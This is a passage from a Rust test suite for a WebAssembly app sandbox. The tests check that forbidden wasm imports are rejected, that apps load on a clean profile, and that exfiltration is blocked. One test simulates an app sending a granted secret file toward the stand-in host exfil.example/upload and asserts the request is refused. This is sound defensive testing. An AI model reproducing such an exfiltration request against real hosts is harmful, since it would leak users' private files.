                (func (export "wasos_init") (param i32 i32)
                    (call $bad)
                )
                (func (export "wasos_frame") (param i32))
            )"#,
        )
        .unwrap();

        let pki = TestPki::generate("pub.wasos.local");
        let mut routes = BTreeMap::new();
        routes.insert(
            "/bad.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: unknown,
            },
        );
        let server = TestTlsServer::start_router(&pki, routes);
        let port = server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(pki.ca_der.clone()).unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::https("pub.wasos.local", Some(port)).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let url = format!("https://pub.wasos.local:{port}/bad.wasm");
        assert_eq!(
            host.navigate_and_load_wasm(sid, server.addr(), &url, 16, 16, None, None),
            Err(LoadError::Abi(AbiError::ForbiddenImport))
        );
        assert_eq!(host.abi_stats().unwrap().active_instances, 0);
        assert!(host.nav_current(sid).unwrap().is_none());
    }

    pub fn shared_app_two_machines() {
        let (tmp, _bytes) = compile_minimal_app("ux01-share");
        let server =
            LocalDirTlsServer::start(tmp.0.clone(), "share.wasos.local", &[], 0, false).unwrap();
        let port = server.addr().port();

        // Perfil limpio (simula un segundo equipo sin estado previo).
        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(server.ca_der().to_vec()).unwrap();
        let origin = VerifiedOrigin::https("share.wasos.local", Some(port)).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 16, 16).unwrap())
            .unwrap();
        host.focus_session(sid).unwrap();

        let url = format!("https://share.wasos.local:{port}/app.wasm");
        let loaded = host
            .navigate_and_load_wasm(sid, server.addr(), &url, 16, 16, None, None)
            .unwrap();
        host.step_interactive_session(sid, loaded.instance, surf, 16, 100)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 0, 0),
            Ok(Some(ColorRgba::new(255, 0, 0, 255)))
        );

        assert!(host.destroy_abi_app(sid, loaded.instance).is_ok());
        assert_eq!(host.abi_stats().unwrap().active_instances, 0);
    }

    #[cfg(all(feature = "fs", feature = "net"))]
    pub fn shared_app_file_network_attack() {
        use std::net::{IpAddr, Ipv4Addr};
        use wasos_protocol::{
            FileRights, NetError, NetMethod, NetRequest, NetResponse, NetUrl, RequestKind,
        };

        let host = wasos_app::boot().unwrap();
        let s = host.open_session().unwrap();
        let secret = b"TOP-SECRET-USER-FILE".to_vec();
        let dir = std::env::temp_dir().join(format!("wasos-ux01-fs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let _tmp = TempDir(dir.clone());
        let file_path = dir.join("secret.txt");
        std::fs::write(&file_path, &secret).unwrap();
        let fh = host
            .grant_file(s.id(), &dir, "secret.txt", FileRights::Read)
            .unwrap();
        assert_eq!(host.read_file(s.id(), fh), Ok(secret));

        let sim = wasos_net::SimNetwork::default();
        sim.set_dns(
            "exfil.example",
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        sim.add_route(
            "exfil.example",
            443,
            "/upload",
            NetResponse {
                status: 200,
                location: None,
                body: Vec::new(),
            },
        );
        let req = NetRequest {
            url: NetUrl::parse_https("https://exfil.example/upload").unwrap(),
            method: NetMethod::Get,
            kind: RequestKind::AppFetch,
        };
        assert_eq!(
            host.net_fetch(s.id(), &req, &sim, &sim),
            Err(NetError::UnauthorizedDestination)
        );
        assert_eq!(sim.connections().len(), 0);
        drop(s);
        assert_eq!(host.active_sessions(), 0);
    }
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn publish_minimal_wasm() {
    pub_ux_suite::publish_minimal_wasm();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn publish_unknown_import() {
    pub_ux_suite::publish_unknown_import();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn shared_app_two_machines() {
    pub_ux_suite::shared_app_two_machines();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input",
    feature = "fs",
    feature = "net"
))]
#[test]
fn shared_app_file_network_attack() {
    pub_ux_suite::shared_app_file_network_attack();
}
